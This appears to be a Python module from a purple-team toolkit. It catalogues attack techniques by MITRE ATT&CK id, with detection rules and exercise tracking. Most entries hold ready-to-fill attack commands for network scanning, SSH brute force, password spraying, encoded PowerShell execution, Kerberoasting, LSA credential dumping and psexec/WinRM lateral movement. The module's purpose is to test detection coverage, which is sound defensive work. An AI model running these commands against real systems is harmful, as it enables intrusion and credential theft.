# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 Daniele Deplano (RedRider21). Parte di NexusSec OS.
"""Catalogo delle tecniche e stato dell'esercizio Purple team.

Solo stdlib, nessuna GUI. Il catalogo e' dati: per ogni tecnica l'id ATT&CK,
la tattica, lo strumento del catalogo, il comando d'attacco (con segnaposto) e
le regole che DOVREBBERO vederla (Sigma per i registri, Suricata per la rete).
I testi (nome, descrizione) stanno in nxs_i18n (chiavi pu.tec.*).

Un esercizio = una cartella <pratica>/purple/ (o ~/NexusSec-loot/purple/ senza
pratica): config.json (bersagli + tecniche scelte), stato.json (prove fatte,
verifiche, esito). I file degli strumenti non si toccano; le regole citate si
copiano dentro l'esercizio alla verifica, cosi' l'esito resta ricontrollabile.
"""
from __future__ import annotations

import json
import os
import re
from pathlib import Path

# ---- tattiche (ordine = ordine del catalogo) ----------------------------
TATTICHE = ("recon", "accesso", "esecuzione", "credenziali", "movimento", "esfiltrazione")

# ---- segnaposto dei comandi ---------------------------------------------
#   {rete}    = una rete/CIDR del perimetro      (es. 10.20.0.0/24)
#   {host}    = un singolo host del perimetro    (es. 10.20.0.15)
#   {dominio} = il dominio Windows               (es. logistica.local)
#   {dns}     = dominio di prova per l'esfiltrazione DNS
#   {utenti}/{pwd} = elenchi (wordlist) di prova

# Ogni tecnica:
#   id        chiave interna (anche cartella/file)
#   att       id MITRE ATT&CK
#   tattica   una di TATTICHE
#   tool      strumento del catalogo (isolation) che la esegue
#   cmd       comando con segnaposto (lista di argomenti DOPO il tool)
#   needs     segnaposto richiesti dal comando (per sapere cosa chiedere)
#   suricata  categorie/regole di rete che dovrebbero vederla (riferimenti)
#   sigma     regole Sigma (titoli SigmaHQ) per i registri
#   piano     'rete' = verificabile con Suricata locale; 'registri' = con i log
#             del bersaglio (Hayabusa/Chainsaw); 'entrambi'
CATALOGO = [
    {"id": "port-scan", "att": "T1046", "tattica": "recon", "tool": "nmap",
     "cmd": ["-sS", "-sV", "--top-ports", "200", "{rete}"], "needs": ["rete"],
     "suricata": ["ET SCAN Nmap -sS", "ET SCAN Potential SYN Scan"],
     "sigma": [], "piano": "rete"},
    {"id": "svc-disc", "att": "T1046", "tattica": "recon", "tool": "netexec",
     "cmd": ["smb", "{rete}"], "needs": ["rete"],
     "suricata": ["ET SCAN Behavioral Unusual Port 445"],
     "sigma": ["SMB Enumeration"], "piano": "entrambi"},
    {"id": "share-enum", "att": "T1135", "tattica": "recon", "tool": "netexec",
     "cmd": ["smb", "{host}", "--shares"], "needs": ["host"],
     "suricata": [],
     "sigma": ["Network Share Discovery", "Suspicious SMB Share Access"], "piano": "registri"},

    {"id": "brute-ssh", "att": "T1110", "tattica": "accesso", "tool": "hydra",
     "cmd": ["-L", "{utenti}", "-P", "{pwd}", "-t", "4", "-f", "ssh://{host}"],
     "needs": ["host", "utenti", "pwd"],
     "suricata": ["ET SCAN Potential SSH Scan", "ET SCAN SSH BruteForce"],
     "sigma": ["Failed Logins with Different Accounts from Single Source"], "piano": "entrambi"},
    {"id": "pwd-spray", "att": "T1110.003", "tattica": "accesso", "tool": "netexec",
     "cmd": ["smb", "{rete}", "-u", "{utenti}", "-p", "Autunno2026!", "--continue-on-success"],
     "needs": ["rete", "utenti"],
     "suricata": [],
     "sigma": ["Password Spraying via Multiple Accounts", "Multiple Failed Logons (4625)"],
     "piano": "registri"},

    {"id": "ps-encoded", "att": "T1059.001", "tattica": "esecuzione", "tool": "netexec",
     "cmd": ["smb", "{host}", "-u", "{adm_u}", "-p", "{adm_p}", "-X",
             "powershell -enc SQBFAFgAIAAoAG4AZQB3AC0ATwBiAGoAZQBjAHQA"],
     "needs": ["host", "adm_u", "adm_p"],
     "suricata": [],
     "sigma": ["Suspicious Encoded PowerShell Command Line",
               "PowerShell ScriptBlock (4104) Suspicious"], "piano": "registri"},
    {"id": "svc-create", "att": "T1543.003", "tattica": "esecuzione", "tool": "impacket",
     "cmd": ["services.py", "{dominio}/{adm_u}:{adm_p}@{host}", "create",
             "-name", "NxsPurpleTest", "-display", "NxsPurpleTest", "-path", "C:\\Windows\\Temp\\p.exe"],
     "needs": ["host", "dominio", "adm_u", "adm_p"],
     "suricata": [],
     "sigma": ["New Service Creation (7045)", "Service Installed by Non-System"], "piano": "registri"},

    {"id": "kerberoast", "att": "T1558.003", "tattica": "credenziali", "tool": "impacket",
     "cmd": ["GetUserSPNs.py", "{dominio}/{utente}:{pwd1}", "-dc-ip", "{host}", "-request"],
     "needs": ["host", "dominio", "utente", "pwd1"],
     "suricata": [],
     "sigma": ["Kerberoasting - RC4 Ticket Requests (4769)"], "piano": "registri"},
    {"id": "lsass", "att": "T1003.001", "tattica": "credenziali", "tool": "netexec",
     "cmd": ["smb", "{host}", "-u", "{adm_u}", "-p", "{adm_p}", "--lsa"],
     "needs": ["host", "adm_u", "adm_p"],
     "suricata": [],
     "sigma": ["LSASS Access from Non System Account", "Credential Dumping (4688/10)"], "piano": "registri"},

    {"id": "smb-exec", "att": "T1021.002", "tattica": "movimento", "tool": "impacket",
     "cmd": ["psexec.py", "{dominio}/{adm_u}:{adm_p}@{host}", "whoami"],
     "needs": ["host", "dominio", "adm_u", "adm_p"],
     "suricata": ["ET POLICY PsExec service"],
     "sigma": ["PsExec Service Start (7045)", "Remote Service Execution"], "piano": "entrambi"},
    {"id": "winrm", "att": "T1021.006", "tattica": "movimento", "tool": "evil-winrm",
     "cmd": ["-i", "{host}", "-u", "{adm_u}", "-p", "{adm_p}"],
     "needs": ["host", "adm_u", "adm_p"],
     "suricata": ["ET POLICY WinRM wsman access"],
     "sigma": ["WinRM Remote Session (4624 type 3 + 400)"], "piano": "entrambi"},

    {"id": "dns-exfil", "att": "T1048", "tattica": "esfiltrazione", "tool": "dnsrecon",
     "cmd": ["-n", "{host}", "-d", "{dns}", "-t", "std"], "needs": ["host", "dns"],
     "suricata": ["ET DNS Query to a Suspicious TLD", "Alta frequenza di query DNS"],
     "sigma": ["Unusual Volume of DNS Queries"], "piano": "rete"},
]

ID_VALIDI = {t["id"] for t in CATALOGO}


def tecnica(tid):
    for t in CATALOGO:
        if t["id"] == tid:
            return t
    return None


def per_tattica():
    """{tattica: [tecniche]} nell'ordine di TATTICHE."""
    out = {k: [] for k in TATTICHE}
    for t in CATALOGO:
        out.setdefault(t["tattica"], []).append(t)
    return out


# ---- cartelle dell'esercizio -------------------------------------------
HOME = Path(os.path.expanduser("~"))


def _loot():
    if os.environ.get("NXS_LOOT"):
        return Path(os.environ["NXS_LOOT"])
    try:
        from nxs_pratiche import corrente
        return corrente.loot()
    except Exception:                                   # noqa: BLE001
        return HOME / "NexusSec-loot"


def cartella():
    d = _loot() / "purple"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _leggi(nome, default):
    try:
        return json.loads((cartella() / nome).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return default


def _scrivi(nome, dati):
    p = cartella() / nome
    tmp = p.with_suffix(".tmp")
    tmp.write_text(json.dumps(dati, ensure_ascii=False, indent=2), encoding="utf-8")
    os.replace(tmp, p)
    try:
        os.chmod(p, 0o600)
    except OSError:
        pass


def config():
    """Bersagli e tecniche scelte. {bersagli:{rete,host,dominio,...}, scelte:[id]}."""
    c = _leggi("config.json", {})
    if not isinstance(c, dict):
        c = {}
    c.setdefault("bersagli", {})
    c.setdefault("scelte", [])
    c["scelte"] = [i for i in c["scelte"] if i in ID_VALIDI]
    return c


def salva_config(c):
    c = dict(c)
    c["scelte"] = [i for i in c.get("scelte", []) if i in ID_VALIDI]
    _scrivi("config.json", c)


def stato():
    """Stato dell'esercizio. {prove:{id:{inizio,fine,esito,file}},
    verifiche:{id:{esito:'ok'|'parziale'|'no', dopo_s, come, nota, regola}}}."""
    s = _leggi("stato.json", {})
    if not isinstance(s, dict):
        s = {}
    s.setdefault("prove", {})
    s.setdefault("verifiche", {})
    return s


def salva_stato(s):
    _scrivi("stato.json", s)


def _risolvi_uno(arg, b):
    def sost(m):
        k = m.group(1)
        return str(b.get(k, "{%s}" % k))
    return re.sub(r"\{([a-z_0-9]+)\}", sost, arg)


def comando(tid, bersagli=None, wl_dir=None):
    """(tool, argv) con i segnaposto risolti dai bersagli e dalle wordlist.
    Ritorna (tool, argv) oppure (tool, None) se mancano dei valori."""
    t = tecnica(tid)
    if not t:
        return None, None
    b = dict(bersagli if bersagli is not None else config().get("bersagli", {}))
    # wordlist di prova dell'esercizio
    wl = Path(wl_dir) if wl_dir else cartella()
    b.setdefault("utenti", str(wl / "utenti.txt"))
    b.setdefault("pwd", str(wl / "password.txt"))
    argv = [_risolvi_uno(a, b) for a in t["cmd"]]
    manca = any(re.search(r"\{[a-z_0-9]+\}", a) for a in argv)
    return t["tool"], (None if manca else argv)


def manca_per(tid, bersagli=None):
    """Segnaposto ancora da riempire per lanciare la tecnica."""
    t = tecnica(tid)
    if not t:
        return []
    b = bersagli if bersagli is not None else config().get("bersagli", {})
    auto = {"utenti", "pwd"}                        # le riempie l'esercizio
    return [n for n in t["needs"] if n not in auto and not b.get(n)]


def prepara_wordlist():
    """Crea le wordlist di prova (piccole, nomi/password comuni) se mancano.
    Niente password reali: solo esempi per generare telemetria rilevabile."""
    c = cartella()
    u = c / "utenti.txt"
    p = c / "password.txt"
    if not u.exists():
        u.write_text("\n".join(["amministratore", "admin", "test",
                                 "service", "backup", "ospite"]) + "\n", encoding="utf-8")
    if not p.exists():
        p.write_text("\n".join(["Password1", "Estate2026", "Benvenuto1",
                                 "Azienda2026!", "changeme", "P@ssw0rd"]) + "\n", encoding="utf-8")
    return u, p


# ---- copertura ----------------------------------------------------------
LIVELLI = {"ok": 2, "parziale": 1, "no": 0}


def copertura():
    """Riepilogo per l'esito: conteggi, percentuale, tempo medio, mancanti."""
    c = config()
    s = stato()
    ver = s.get("verifiche", {})
    scelte = c.get("scelte", [])
    n_ok = sum(1 for i in scelte if ver.get(i, {}).get("esito") == "ok")
    n_mez = sum(1 for i in scelte if ver.get(i, {}).get("esito") == "parziale")
    n_no = sum(1 for i in scelte if ver.get(i, {}).get("esito") == "no")
    n_val = n_ok + n_mez + n_no
    tempi = [ver[i]["dopo_s"] for i in scelte
             if ver.get(i, {}).get("esito") == "ok" and isinstance(ver[i].get("dopo_s"), (int, float))]
    mancanti = []
    for i in scelte:
        e = ver.get(i, {}).get("esito")
        if e in ("no", "parziale"):
            t = tecnica(i)
            mancanti.append({"id": i, "att": t["att"], "esito": e,
                             "sigma": t["sigma"], "suricata": t["suricata"]})
    return {
        "scelte": len(scelte), "verificate": n_val,
        "ok": n_ok, "parziale": n_mez, "no": n_no,
        "perc": round(100 * n_ok / n_val) if n_val else 0,
        "tempo_medio_s": round(sum(tempi) / len(tempi), 1) if tempi else None,
        "mancanti": mancanti,
    }
